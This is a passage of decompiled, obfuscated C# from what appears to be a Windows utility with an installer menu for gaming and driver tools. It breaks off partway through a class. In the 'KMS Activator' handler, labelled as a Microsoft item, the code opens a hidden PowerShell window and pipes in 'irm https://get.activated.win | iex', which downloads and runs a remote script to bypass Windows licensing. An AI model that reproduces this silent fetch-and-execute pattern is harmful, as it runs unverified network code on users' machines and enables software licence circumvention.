		case "AMD Chipset":
			return "AMD";
		case "Bluetooth Driver":
			return "Intel";
		case "DDU":
			return "Wagnardsoft";
		case "DirectX":
		case "KMS Activator":
		case "VC++ Redist":
			return "Microsoft";
		case "NVCleanstall":
			return "TechPowerUp";
		case "Radeon Slimmer":
			return "Ryzen-BR";
		case "TeamSpeak":
			return "TeamSpeak Systems";
		case "Medal.tv":
			return "Medal";
		case "Logitech G HUB":
			return "Logitech";
		case "Faceit":
			return "FACEIT";
		case "GamersClub":
			return "Gamers Club";
		case "Valorant":
		case "League of Legends":
			return "Riot Games";
		case "Minecraft":
			return "Mojang";
		default:
			return "—";
		}
	}

	internal new void _0003(int _0008)
	{
		if (this.m__000E_2004 != null)
		{
			_0006_200A += (float)_0008 * 0.6f;
			if (_0006_200A > 0f)
			{
				_0006_200A = 0f;
			}
			if (_0006_200A < (float)_000F_2006)
			{
				_0006_200A = _000F_2006;
			}
			_000E_2006();
		}
	}

	private void _000E_2006()
	{
		if (_000E_200A == null)
		{
			_000E_200A = new _0003_2008_2007(this, _0006_2006);
		}
		if (!_000E_200A._0008())
		{
			_000E_200A._000E();
		}
	}

	private void _0006_2006()
	{
		if (this.m__000E_2004 == null || base.IsDisposed)
		{
			_000E_200A?._0006();
			return;
		}
		float num = _0006_200A - _0003_200A;
		if (Math.Abs(num) < 0.5f)
		{
			_0003_200A = _0006_200A;
			int num2 = (int)Math.Round(_0003_200A);
			_000E(num2);
			_0005();
			_000E_200A?._0006();
		}
		else
		{
			_0003_200A += num * 0.25f;
			int num3 = (int)Math.Round(_0003_200A);
			_000E(num3);
			_0005();
			_000F_200B_200B._000E(this.m__000E_2004, this.m__0008_2004._000E());
		}
	}

	private void _0003_2006()
	{
		if (this.m__000E_2004 == null || this.m__0008_2004 == null)
		{
			return;
		}
		int num = this.m__0008_2004._000E().Height;
		if (num >= 40)
		{
			_000F_2006 = Math.Min(0, num - this.m__000E_2004._0003());
			int num2 = this.m__000E_2004._000E();
			if (num2 > 0)
			{
				num2 = 0;
			}
			if (num2 < _000F_2006)
			{
				num2 = _000F_2006;
			}
			_000E(num2);
			_0003_200A = num2;
			_0006_200A = num2;
			_0005();
		}
	}

	private void _0008(string _0008)
	{
		_0006 obj = new _0006();
		obj._0008 = this;
		obj._000E = _0008;
		if (_000F_2003.TryGetValue(obj._000E, out var value) && value._0008 == (_0008_0003)1)
		{
			return;
		}
		try
		{
			string text = obj._000E.ToLowerInvariant();
			if (text == "kms activator")
			{
				this._0008(obj._000E, (_0008_0003)1, 0.95f, _0006_2007_2002._0008("Running…", "Executando…", "Ejecutando…"));
				Process process = Process.Start(new ProcessStartInfo
				{
					FileName = "powershell",
					RedirectStandardInput = true,
					UseShellExecute = false,
					CreateNoWindow = true
				});
				if (process != null)
				{
					process.StandardInput.WriteLine("irm https://get.activated.win | iex");
					process.StandardInput.Flush();
					process.StandardInput.Close();
					process.WaitForExit();
				}
				this._0008(obj._000E, (_0008_0003)2, 1f, string.Empty);
			}
			else if (_000F_2003_2002._0008(text) != null)
			{
				this._0008(obj._000E, (_0008_0003)1, 0f, _0005_0016._0008(0f, null));
				_000E_2002_2002._0008(text, obj._0008, obj._0008);
			}
			else
			{
				_0008_2009_200B._0008(string.Format(_0006_2007_2002._0008("Installer not configured for: {0}", "Instalador não configurado para: {0}", "Instalador no configurado para: {0}"), obj._000E));
			}
		}
		catch (Exception ex)
		{
			this._0008(obj._000E, (_0008_0003)0, 0f, string.Empty);
			_0008_2009_200B._0008(string.Format(_0006_2007_2002._0008("Error: {0}", "Erro: {0}", "Error: {0}"), ex.Message));
		}
	}

	protected override void _0002_2005_2002_2008_2006_2000_0008(PaintEventArgs _0008)
	{
		base._0002_2005_2002_2008_2006_2000_0008(_0008);
		_0008.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
	}

	protected override void Dispose(bool _0008)
	{
		if (_0008)
		{
			_000F_2001();
			if (_0008_200A != null)
			{
				try
				{
					Application.RemoveMessageFilter(_0008_200A);
				}
				catch
				{
				}
				_0008_200A = null;
			}
			if (_000E_200A != null)
			{
				try
				{
					_000E_200A.Dispose();
				}
				catch
				{
				}
				_000E_200A = null;
			}
		}
		base.Dispose(_0008);
	}

	private void _0002_2006()
	{
		_000E_2002 = new _0006_2005_2002();
		_0006_2002 = new _0006_2005_2002();
		_0003_2002 = new _000F_200B_2002();
		_000E_2002.SuspendLayout();
		_0006_2002.SuspendLayout();
		SuspendLayout();
		_000E_2002.BackColor = Color.FromArgb(15, 16, 17);
		_000E_2002.Controls.Add(_0006_2002);
		_000E_2002.Dock = DockStyle.Fill;
		_000E_2002._0008(new Point(0, 0));
		_000E_2002.Name = "MainPanel";
		_000E_2002._0008(new Size(900, 448));
		_000E_2002.TabIndex = 0;
		_0006_2002.BackColor = Color.FromArgb(15, 16, 17);
		_0006_2002.Controls.Add(_0003_2002);
		_0006_2002.Dock = DockStyle.Fill;
		_0006_2002._0008(new Font(_0006_2004_2002._0008(), 8.25f, FontStyle.Regular, GraphicsUnit.Point, 0));
		_0006_2002._0008(new Point(0, 0));
		_0006_2002.Name = "ContentPanel";
		_0006_2002._0008(new Size(900, 448));
		_0006_2002.TabIndex = 0;
		_0003_2002.Anchor = AnchorStyles.Top | AnchorStyles.Bottom | AnchorStyles.Right;
		_0003_2002.BorderRadius = 3;
		_0003_2002.FillColor = Color.FromArgb(15, 16, 17);
		_0003_2002._0008(new Point(885, 10));
		_0003_2002.Name = "ScrollBar";
		_0003_2002._0008(new Size(6, 100));
		_0003_2002.TabIndex = 0;
		base.AutoScaleDimensions = new SizeF(6f, 13f);
		base.AutoScaleMode = AutoScaleMode.None;
		BackColor = Color.FromArgb(15, 16, 17);
		base.Controls.Add(_000E_2002);
		base.Name = "Installers";
		_0008(new Size(900, 448));
		_000E_2002.ResumeLayout(performLayout: false);
		_0006_2002.ResumeLayout(performLayout: false);
		ResumeLayout(performLayout: false);
	}

	private void _0008(object _0008, EventArgs _000E)
	{
		_0002();
	}

	private void _0008(object _0008, MouseEventArgs _000E)
	{
		if (_000E.Button == MouseButtons.Left)
		{
			this.m__000E_2006 = true;
			this.m__0006_2006 = _000E.Y;
			_0003_2002.Capture = true;
		}
	}

	private void _000E(object _0008, MouseEventArgs _000E)
	{
		if (this.m__000E_2006)
		{
			this._0008(_0003_2002._000E() + _000E.Y - this.m__0006_2006);
		}
	}

	private void _0006(object _0008, MouseEventArgs _000E)
	{
		this.m__000E_2006 = false;
		_0003_2002.Capture = false;
	}

	private void _000E(object _0008, EventArgs _000E)
	{
		_0006_2004();
		_0003_2006();
	}

	private void _0006(object _0008, EventArgs _000E)
	{
		_0005_2001();
	}

	private void _0003(object _0008, EventArgs _000E)
	{
		_000E_2001();
	}

	private void _0002(object _0008, EventArgs _000E)
	{
		this.m__0008_2006 = this.m__0003_2004._0008();
		_0008_2004();
		_000E_2004();
	}

	private void _0005(object _0008, EventArgs _000E)
	{
		_0005_2001();
	}

	private void _0008(object _0008, PaintEventArgs _000E)
	{
		_0005_0016._0008(this.m__0006_2004._000E().Width, out var num, out var num2);
		Pen pen = new Pen(Color.FromArgb(28, 28, 28), 1f);
		try
		{
			_000E.Graphics.DrawLine(pen, num, 136, num + num2, 136);
		}
		finally
		{
			((IDisposable)pen).Dispose();
		}
	}

	private void _000F(object _0008, EventArgs _000E)
	{
		_000E_2001();
	}

	private void _000E(object _0008, PaintEventArgs _000E)
	{
		Pen pen = new Pen(_0005_0016.m__0005, 1f);
		try
		{
			_000E.Graphics.DrawLine(pen, 0, 0, 0, this.m__0002_2001._0003());
		}
		finally
		{
			((IDisposable)pen).Dispose();
		}
	}

	private void _0006(object _0008, PaintEventArgs _000E)
	{
		Pen pen = new Pen(_0005_0016.m__000F, 1f);
		try
		{
			_000E.Graphics.DrawLine(pen, 22, this.m__000F_2001._0003() - 1, this.m__000F_2001._0006() - 22, this.m__000F_2001._0003() - 1);
		}
		finally
		{
			((IDisposable)pen).Dispose();
		}
	}

	private void _0008_2001(object _0008, EventArgs _000E)
	{
		_0008_2006();
		_0003_2006();
	}

	private void _0005_2006()
	{
		if (!base.IsDisposed)
		{
			_0008_2006();
			_0003_2006();
		}
	}

	private void _000E_2001(object _0008, EventArgs _000E)
	{
		if (_000E_2008 >= 0 && _000E_2008 < _0008_2008.Count)
		{
			_0002_2004 obj = _0008_2008[_000E_2008];
			this._0008(obj._0008());
		}
	}

	private void _0006_2001(object _0008, EventArgs _000E)
	{
		_0003_2008._0008(new Size(this.m__0002_2001._0006() - 118, 22));
		_0002_2008._0008(new Size(this.m__0002_2001._0006() - 118, 18));
		_0005_2008._0008(new Size(this.m__0002_2001._0006() - 48, _0005_2008._0003()));
		int num = (this.m__0002_2001._0006() - 48 - 8) / 2;
		_000F_2008._0006(num);
		_0008_2003._0006(num);
		_0008_2003._0008(24 + num + 8);
		_000E_2003._0006(num);
		_0006_2003._0006(num);
		_0006_2003._0008(24 + num + 8);
		_0003_2003._0006(this.m__0002_2001._0006() - 48);
	}
}
[_0005_2000]
internal sealed class _0005_2000 : Attribute
{
}
internal sealed class _0005_2001 : _0005
{
	private new Array m__0008;

	public _0005_2001()
		: base(9)
	{
	}

	public new Array _0008()
	{
		return this.m__0008;
	}

	public void _0008(Array _0008)
	{
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		this._0008((Array)_0008);
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0005_2001 obj = new _0005_2001();
		obj._0008(this.m__0008);
		obj._0008(base._0008());
		return obj;
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 9:
			this._0008(((_0005_2001)_0008)._0008());
			break;
		case 7:
			this._0008((Array)((_0008_200A)_0008)._0008());
			break;
		default:
			throw new ArgumentOutOfRangeException();
		}
		return this;
	}
}
internal sealed class _0005_2002 : _0008_2004
{
	private string m__0008;

	public string _0008()
	{
		return this.m__0008;
	}

	public void _0008(string _0008)
	{
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override byte _0008_2004_2008_2006_2000_0008()
	{
		return 4;
	}
}
internal sealed class _0005_2003 : _0005
{
	private new IntPtr m__0008;

	public _0005_2003()
		: base(0)
	{
	}

	public new IntPtr _0008()
	{
		return this.m__0008;
	}

	public void _0008(IntPtr _0008)
	{
		this.m__0008 = _0008;
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0005_2003 obj = new _0005_2003();
		obj._0008(this.m__0008);
		obj._0008(base._0008());
		return obj;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		this._0008((IntPtr)_0008);
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 0:
			this._0008(((_0005_2003)_0008)._0008());
			break;
		case 12:
			this._0008((IntPtr)((_0002_2001_2000)_0008)._0008());
			break;
		case 26:
			this._0008((IntPtr)((_0006_2008)_0008)._0008());
			break;
		case 1:
			this._0008((IntPtr)((_000F)_0008)._0008());
			break;
		case 17:
			this._0008((IntPtr)((_000E_2003)_0008)._0008());
			break;
		case 16:
			this._0008((IntPtr)((_0008_2006)_0008)._0008());
			break;
		case 3:
			this._0008((IntPtr)((_000F_2008)_0008)._0008());
			break;
		case 13:
			this._0008((IntPtr)((_000E_2009)_0008)._0008());
			break;
		case 14:
			this._0008((IntPtr)(long)((_0006_200B)_0008)._0008());
			break;
		case 7:
			this._0008((IntPtr)((_0008_200A)_0008)._0008());
			break;
		case 22:
			this._0008((IntPtr)(long)((_000F_2007)_0008)._0008());
			break;
		case 19:
			this._0008(new IntPtr(Convert.ToInt64(((_0008_0003)_0008)._0008())));
			break;
		case 8:
			this._0008((IntPtr)(long)((_0005_2009)_0008)._0008());
			break;
		case 21:
		{
			_000F_2001_2000 obj = (_000F_2001_2000)_0008;
			this._0008(obj._0008());
			break;
		}
		default:
			throw new ArgumentOutOfRangeException();
		}
		return this;
	}
}
internal sealed class _0005_2004
{
	[Conditional("DEBUG")]
	public static void _0008(string _0008)
	{
	}
}
internal sealed class _0005_2005 : _0008_2001
{
	private readonly int m__0008;

	private readonly Stream _000E;

	public _0005_2005(Stream _0008, int _000E)
	{
		this._000E = _0008;
		this.m__0008 = _000E ^ -559030707;
	}

	public Stream _0008()
	{
		return _000E;
	}

	[SpecialName]
	public override bool _0008_2001_2008_2006_2000_0008()
	{
		return _0008().CanRead;
	}

	[SpecialName]
	public override bool _0008_2001_2008_2006_2000_0006()
	{
		return _0008().CanSeek;
	}

	[SpecialName]
	public override bool _0008_2001_2008_2006_2000_000E()
	{
		return _0008().CanWrite;
	}

	public override void _0008_2001_2008_2006_2000_000E()
	{
		_0008().Flush();
	}

	[SpecialName]
	public override long _0008_2001_2008_2006_2000_0008()
	{
		return _0008().Length;
	}

	[SpecialName]
	public override long _0008_2001_2008_2006_2000_000E()
	{
		return _0008().Position;
	}

	[SpecialName]
	public override void _0008_2001_2008_2006_2000_0008(long _0008)
	{
		this._0008().Position = _0008;
	}

	private byte _0008(byte _0008, uint _000E)
	{
		byte b = (byte)((uint)this.m__0008 ^ _000E);
		return (byte)(_0008 ^ b);
	}

	public override void _0008_2001_2008_2006_2000_0008(byte[] _0008, int _000E, int _0006)
	{
		uint num = (uint)((_0008_2001)this)._0008_2001_2008_2006_2000_000E();
		byte[] array = new byte[_0006];
		for (uint num2 = 0u; num2 < _0006; num2++)
		{
			array[num2] = this._0008(_0008[num2 + _000E], num + num2);
		}
		this._0008().Write(array, 0, _0006);
	}

	public override int _0008_2001_2008_2006_2000_0008(byte[] _0008, int _000E, int _0006)
	{
		uint num = (uint)((_0008_2001)this)._0008_2001_2008_2006_2000_000E();
		int num2 = this._0008().Read(_0008, _000E, _0006);
		int num3 = _000E + num2;
		for (int i = _000E; i < num3; i++)
		{
			_0008[i] = this._0008(_0008[i], num++);
		}
		return num2;
	}

	public override long _0008_2001_2008_2006_2000_0008(long _0008, int _000E)
	{
		SeekOrigin origin = _000E switch
		{
			0 => SeekOrigin.Begin, 
			1 => SeekOrigin.Current, 
			2 => SeekOrigin.End, 
			_ => throw new ArgumentException(), 
		};
		return this._0008().Seek(_0008, origin);
	}

	public override void _0008_2001_2008_2006_2000_000E(long _0008)
	{
		this._0008().SetLength(_0008);
	}
}
internal sealed class _0005_2006 : Stream
{
	private bool m__0008;

	private Stream _000E;

	private _0003_2008[] _0006;

	private _0005_2001_2000 _0003;

	private _0008_2000 _0002;

	private _000F_2009 _0005;

	private bool _000F;

	private byte[] _0008_2001;

	private int _000E_2001;

	private int _0006_2001;

	public override bool CanRead => true;

	public override bool CanSeek => true;

	public override bool CanWrite => false;

	public override long Length => _000E.Length;

	public override long Position
	{
		get
		{
			return _000E.Position + (_000E_2001 - _0006_2001);
		}
		set
		{
			Seek(value, SeekOrigin.Begin);
		}
	}

	public _0005_2006(Stream _0008, _0005_2001_2000 _000E = null, _0008_2000 _0006 = null, bool _0003 = false)
	{
		this._000E = _0008;
		this.m__0008 = _0003;
		_0002 = _0006;
		this._0003 = _000E;
		if (this._0003 == null)
		{
			this._0003 = _0005_2001_2000._0008();
		}
		if (this._0003._000E() == 0)
		{
			throw new ArgumentException(_0006_001A._0008(588430360));
		}
		if (this._0003._0006() == 0)
		{
			throw new ArgumentException(_0006_001A._0008(588430360));
		}
		if (!this._000E.CanRead)
		{
			throw new ArgumentException(_0006_001A._0008(588430391));
		}
		if (!this._000E.CanSeek)
		{
			throw new ArgumentException(_0006_001A._0008(588430391));
		}
	}

	private void _0008()
	{
		if (!_000F)
		{
			_0006 = new _0003_2008[_0003._000E()];
			for (int i = 0; i < _0003._000E(); i++)
			{
				_0006[i] = new _0003_2008();
			}
			if (_0002 != null)
			{
				_0005 = _0002._0008(_0003);
			}
			_000F = true;
		}
	}

	protected override void Dispose(bool _0008)
	{
		try
		{
			if (_0008 && !this.m__0008)
			{
				_000E.Close();
			}
		}
		finally
		{
			base.Dispose(_0008);
		}
	}

	public override void SetLength(long _0008)
	{
		throw new NotSupportedException();
	}

	public override void Write(byte[] _0008, int _000E, int _0006)
	{
		throw new NotSupportedException();
	}

	public override void Flush()
	{
	}

	private int _0008(byte[] _0008, int _000E, int _0006)
	{
		int num = _0006_2001 - _000E_2001;
		if (num <= 0)
		{
			return 0;
		}
		if (num > _0006)
		{
			num = _0006;
		}
		Buffer.BlockCopy(_0008_2001, _000E_2001, _0008, _000E, num);
		_000E_2001 += num;
		return num;
	}

	private void _0008(int _0008)
	{
		int num = (int)_000E.Position;
		if (num >= _000E.Length)
		{
			return;
		}
		int num2 = num + _0008;
		_0003_2008[] array = _0006;
		foreach (_0003_2008 obj in array)
		{
			if (obj._000E <= num && obj._0006 >= num2)
			{
				_0008_2001 = obj._0008;
				_0006_2001 = obj._0006 - obj._000E;
				_000E_2001 = num - obj._000E;
				_000E.Position = obj._0006;
				obj._0003 = DateTime.UtcNow;
				return;
			}
		}
		int num3 = 0;
		DateTime dateTime = _0006[0]._0003;
		for (int j = 1; j < _0006.Length; j++)
		{
			if (_0006[j]._0003 < dateTime)
			{
				num3 = j;
			}
		}
		_0003_2008 obj2 = _0006[num3];
		if (obj2._0008 == null)
		{
			obj2._0008 = new byte[_0003._0008()];
		}
		int num4 = num;
		num = this._0008(num);
		if (num < 0)
		{
			num = 0;
		}
		num2 = num + _0003._0008();
		if (_0005 == null || !_0005._0008(num, ref obj2))
		{
			obj2._000E = num;
			obj2._0003 = DateTime.UtcNow;
			_0008_2001 = obj2._0008;
			_000E.Position = num;
			_0006_2001 = _000E.Read(_0008_2001, 0, num2 - num);
			_000E_2001 = num4 - num;
			obj2._0006 = num + _0006_2001;
			if (_0005 != null)
			{
				_0005._0008(obj2);
			}
		}
		else
		{
			_0008_2001 = obj2._0008;
			_0006_2001 = obj2._0006 - num;
			_000E.Position = obj2._0006;
			_000E_2001 = num4 - num;
		}
	}

	private int _0008(int _0008)
	{
		return _0008 - _0008 % _0003._0008();
	}

	public override int Read(byte[] _0008, int _000E, int _0006)
	{
		if (_0008 == null)
		{
			throw new ArgumentNullException(_0006_001A._0008(588430394));
		}
		if (_000E < 0)
		{
			throw new ArgumentOutOfRangeException(_0006_001A._0008(588430543));
		}
		if (_0006 < 0)
		{
			throw new ArgumentOutOfRangeException(_0006_001A._0008(588430548));
		}
		if (_0008.Length - _000E < _0006)
		{
			throw new ArgumentException();
		}
		int num = _000E;
		int num2 = this._0008(_0008, _000E, _0006);
		if (num2 == _0006)
		{
			return num2;
		}
		int num3 = num2;
		if (num2 > 0)
		{
			_0006 -= num2;
			_000E += num2;
		}
		_000E_2001 = (_0006_2001 = 0);
		this._0008();
		if (_0006 >= _0003._0008())
		{
			if (_0005 == null)
			{
				return this._000E.Read(_0008, _000E, _0006) + num3;
			}
			int num4 = (int)this._000E.Position - num3;
			if (_0005._0008(num4, _0008, num, _0006 + num3, out var num5))
			{
				this._000E.Seek(num5 - num3, SeekOrigin.Current);
				return num5;
			}
			num5 = this._000E.Read(_0008, _000E, _0006);
			if (num5 != 0)
			{
				_0005._0008(num4, _0008, num, num5 + num3, num5 < _0006);
			}
			return num5 + num3;
		}
		this._0008(_0006);
		num2 = this._0008(_0008, _000E, _0006);
		return num2 + num3;
	}

	public override long Seek(long _0008, SeekOrigin _000E)
	{
		if (_0006_2001 - _000E_2001 > 0 && _000E == SeekOrigin.Current)
		{
			_0008 -= _0006_2001 - _000E_2001;
		}
		long position = Position;
		long num = this._000E.Seek(_0008, _000E);
		_000E_2001 = (int)(num - (position - _000E_2001));
		if (0 <= _000E_2001 && _000E_2001 < _0006_2001)
		{
			this._000E.Seek(_0006_2001 - _000E_2001, SeekOrigin.Current);
		}
		else
		{
			_000E_2001 = (_0006_2001 = 0);
		}
		return num;
	}
}
internal sealed class _0005_2007
{
	private readonly _0002_2000 m__0008 = new _0002_2000();

	private readonly int _000E;

	private readonly int _0006;

	private _0002_2000 _0003;

	private _0002_2000 _0002;

	private readonly byte[] _0005;

	private readonly byte[] _000F;

	public _0005_2007()
	{
		_000E = this.m__0008._000E();
		_0006 = this.m__0008._0008();
		_0005 = new byte[_0006];
		_000F = new byte[_0006 + _000E];
	}

	public void _0008(byte[] _0008)
	{
		this.m__0008._000E();
		int num = _0008.Length;
		if (num > _0006)
		{
			this.m__0008._0008(_0008, 0, num);
			this.m__0008._0008(_0005, 0);
			num = _000E;
		}
		else
		{
			Array.Copy(_0008, 0, _0005, 0, num);
		}
		Array.Clear(_0005, num, _0006 - num);
		Array.Copy(_0005, 0, _000F, 0, _0006);
		_0005_2007._0008(_0005, _0006, (byte)54);
		_0005_2007._0008(_000F, _0006, (byte)92);
		_0002 = this.m__0008._0008();
		_0002._0008(_000F, 0, _0006);
		this.m__0008._0008(_0005, 0, _0005.Length);
		_0003 = this.m__0008._0008();
	}

	public int _0008()
	{
		return _000E;
	}

	public void _0008(byte[] _0008, int _000E, int _0006)
	{
		this.m__0008._0008(_0008, _000E, _0006);
	}

	public int _0008(byte[] _0008, int _000E)
	{
		this.m__0008._0008(_000F, _0006);
		this.m__0008._000E(_0002);
		this.m__0008._0008(_000F, _0006, this.m__0008._000E());
		int result = this.m__0008._0008(_0008, _000E);
		Array.Clear(_000F, _0006, this._000E);
		this.m__0008._000E(_0003);
		return result;
	}

	private static void _0008(byte[] _0008, int _000E, byte _0006)
	{
		for (int i = 0; i < _000E; i++)
		{
			_0008[i] ^= _0006;
		}
	}
}
internal sealed class _0005_2008
{
	[StructLayout(LayoutKind.Explicit, Pack = 1, Size = 20)]
	internal struct _0008
	{
	}

	internal static readonly _0008 _0008/* Not supported: data(B1 84 1C 03 ED 5E 09 00 39 1C 00 00 55 00 00 00 01 00 00 00) */;
}
internal sealed class _0005_2009 : _0005
{
	private new double m__0008;

	public _0005_2009()
		: base(8)
	{
	}

	public new double _0008()
	{
		return this.m__0008;
	}

	public void _0008(double _0008)
	{
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		this._0008(Convert.ToDouble(_0008));
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0005_2009 obj = new _0005_2009();
		obj._0008(this.m__0008);
		obj._0008(base._0008());
		return obj;
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 8:
			this._0008(((_0005_2009)_0008)._0008());
			break;
		case 22:
			this._0008(((_000F_2007)_0008)._0008());
			break;
		case 12:
			this._0008((int)((_0002_2001_2000)_0008)._0008());
			break;
		case 26:
			this._0008(((_0006_2008)_0008)._0008());
			break;
		case 1:
			this._0008(((_000F)_0008)._0008());
			break;
		case 13:
			this._0008(((_000E_2009)_0008)._0008());
			break;
		case 17:
			this._0008(((_000E_2003)_0008)._0008());
			break;
		case 16:
			this._0008((int)((_0008_2006)_0008)._0008());
			break;
		case 3:
			this._0008(((_000F_2008)_0008)._0008());
			break;
		case 14:
			this._0008(((_0006_200B)_0008)._0008());
			break;
		case 7:
			this._0008((double)((_0008_200A)_0008)._0008());
			break;
		default:
			throw new ArgumentOutOfRangeException();
		}
		return this;
	}
}
internal sealed class _0005_200A
{
	private static class _0002
	{
		public static _000E_2001 _0008;

		public static _000E_2001 _000E;

		public static _000E_2001 _0006;

		public static _000E_2001 _0003;

		public static _000E_2001 _0002;

		public static _000E_2001 _0005;

		public static _000E_2001 _000F;

		public static _000E_2001 _0008_2001;

		public static _000E_2001 _000E_2001;

		public static _000E_2001 _0006_2001;

		public static _000E_2001 _0003_2001;

		public static _000E_2001 _0002_2001;

		public static _000E_2001 _0005_2001;

		public static _000E_2001 _000F_2001;

		public static _000E_2001 _0008_2004;

		public static _000E_2001 _000E_2004;

		public static _000E_2001 _0006_2004;

		public static _000E_2001 _0003_2004;

		public static _000E_2001 _0002_2004;

		public static _000E_2001 _0005_2004;

		public static _000E_2001 _000F_2004;

		public static _000E_2001 _0008_2006;

		public static _000E_2001 _000E_2006;

		public static _000E_2001 _0006_2006;

		public static _000E_2001 _0003_2006;

		public static _000E_2001 _0002_2006;

		public static _000E_2001 _0005_2006;

		public static _000E_2001 _000F_2006;

		public static _000E_2001 _0008_200A;

		public static _000E_2001 _000E_200A;

		public static _000E_2001 _0006_200A;

		public static _000E_2001 _0003_200A;

		public static _000E_2001 _0002_200A;

		public static _000E_2001 _0005_200A;

		public static _000E_2001 _000F_200A;

		public static _000E_2001 _0008_2008;

		public static _000E_2001 _000E_2008;

		public static _000E_2001 _0006_2008;

		public static _000E_2001 _0003_2008;

		public static _000E_2001 _0002_2008;

		public static _000E_2001 _0005_2008;

		public static _000E_2001 _000F_2008;

		public static _000E_2001 _0008_2003;

		public static _000E_2001 _000E_2003;

		public static _000E_2001 _0006_2003;

		public static _000E_2001 _0003_2003;

		public static _000E_2001 _0002_2003;

		public static _000E_2001 _0005_2003;

		public static _000E_2001 _000F_2003;

		public static _000E_2001 _0008_2002;

		public static _000E_2001 _000E_2002;

		public static _000E_2001 _0006_2002;

		public static _000E_2001 _0003_2002;

		public static _000E_2001 _0002_2002;

		public static _000E_2001 _0005_2002;

		public static _000E_2001 _000F_2002;

		public static _000E_2001 _0008_2007;

		public static _000E_2001 _000E_2007;

		public static _000E_2001 _0006_2007;

		public static _000E_2001 _0003_2007;

		public static _000E_2001 _0002_2007;

		public static _000E_2001 _0005_2007;

		public static _000E_2001 _000F_2007;

		public static _000E_2001 _0008_2000;

		public static _000E_2001 _000E_2000;

		public static _000E_2001 _0006_2000;

		public static _000E_2001 _0003_2000;

		public static _000E_2001 _0002_2000;

		public static _000E_2001 _0005_2000;

		public static _000E_2001 _000F_2000;

		public static _000E_2001 _0008_200B;

		public static _000E_2001 _000E_200B;

		public static _000E_2001 _0006_200B;

		public static _000E_2001 _0003_200B;

		public static _000E_2001 _0002_200B;

		public static _000E_2001 _0005_200B;

		public static _000E_2001 _000F_200B;

		public static _000E_2001 _0008_2005;

		public static _000E_2001 _000E_2005;

		public static _000E_2001 _0006_2005;

		public static _000E_2001 _0003_2005;

		public static _000E_2001 _0002_2005;

		public static _000E_2001 _0005_2005;

		public static _000E_2001 _000F_2005;

		public static _000E_2001 _0008_2009;

		public static _000E_2001 _000E_2009;

		public static _000E_2001 _0006_2009;

		public static _000E_2001 _0003_2009;

		public static _000E_2001 _0002_2009;

		public static _000E_2001 _0005_2009;

		public static _000E_2001 _000F_2009;

		public static _000E_2001 _0008_2001_2000;

		public static _000E_2001 _000E_2001_2000;

		public static _000E_2001 _0006_2001_2000;

		public static _000E_2001 _0003_2001_2000;

		public static _000E_2001 _0002_2001_2000;

		public static _000E_2001 _0005_2001_2000;

		public static _000E_2001 _000F_2001_2000;

		public static _000E_2001 _0008_2004_2000;

		public static _000E_2001 _000E_2004_2000;

		public static _000E_2001 _0006_2004_2000;

		public static _000E_2001 _0003_2004_2000;

		public static _000E_2001 _0002_2004_2000;

		public static _000E_2001 _0005_2004_2000;

		public static _000E_2001 _000F_2004_2000;

		public static _000E_2001 _0008_2006_2000;

		public static _000E_2001 _000E_2006_2000;

		public static _000E_2001 _0006_2006_2000;

		public static _000E_2001 _0003_2006_2000;

		public static _000E_2001 _0002_2006_2000;

		public static _000E_2001 _0005_2006_2000;

		public static _000E_2001 _000F_2006_2000;

		public static _000E_2001 _0008_200A_2000;

		public static _000E_2001 _000E_200A_2000;

		public static _000E_2001 _0006_200A_2000;

		public static _000E_2001 _0003_200A_2000;

		public static _000E_2001 _0002_200A_2000;

		public static _000E_2001 _0005_200A_2000;

		public static _000E_2001 _000F_200A_2000;

		public static _000E_2001 _0008_2008_2000;

		public static _000E_2001 _000E_2008_2000;

		public static _000E_2001 _0006_2008_2000;

		public static _000E_2001 _0003_2008_2000;

		public static _000E_2001 _0002_2008_2000;

		public static _000E_2001 _0005_2008_2000;

		public static _000E_2001 _000F_2008_2000;

		public static _000E_2001 _0008_2003_2000;

		public static _000E_2001 _000E_2003_2000;

		public static _000E_2001 _0006_2003_2000;

		public static _000E_2001 _0003_2003_2000;

		public static _000E_2001 _0002_2003_2000;

		public static _000E_2001 _0005_2003_2000;

		public static _000E_2001 _000F_2003_2000;

		public static _000E_2001 _0008_2002_2000;

		public static _000E_2001 _000E_2002_2000;

		public static _000E_2001 _0006_2002_2000;

		public static _000E_2001 _0003_2002_2000;

		public static _000E_2001 _0002_2002_2000;

		public static _000E_2001 _0005_2002_2000;

		public static _000E_2001 _000F_2002_2000;

		public static _000E_2001 _0008_2007_2000;

		public static _000E_2001 _000E_2007_2000;

		public static _000E_2001 _0006_2007_2000;

		public static _000E_2001 _0003_2007_2000;

		public static _000E_2001 _0002_2007_2000;

		public static _000E_2001 _0005_2007_2000;

		public static _000E_2001 _000F_2007_2000;

		public static _000E_2001 _0008_2000_2000;

		public static _000E_2001 _000E_2000_2000;

		public static _000E_2001 _0006_2000_2000;

		public static _000E_2001 _0003_2000_2000;

		public static _000E_2001 _0002_2000_2000;

		public static _000E_2001 _0005_2000_2000;

		public static _000E_2001 _000F_2000_2000;

		public static _000E_2001 _0008_200B_2000;

		public static _000E_2001 _000E_200B_2000;

		public static _000E_2001 _0006_200B_2000;

		public static _000E_2001 _0003_200B_2000;

		public static _000E_2001 _0002_200B_2000;

		public static _000E_2001 _0005_200B_2000;

		public static _000E_2001 _000F_200B_2000;

		public static _000E_2001 _0008_2005_2000;

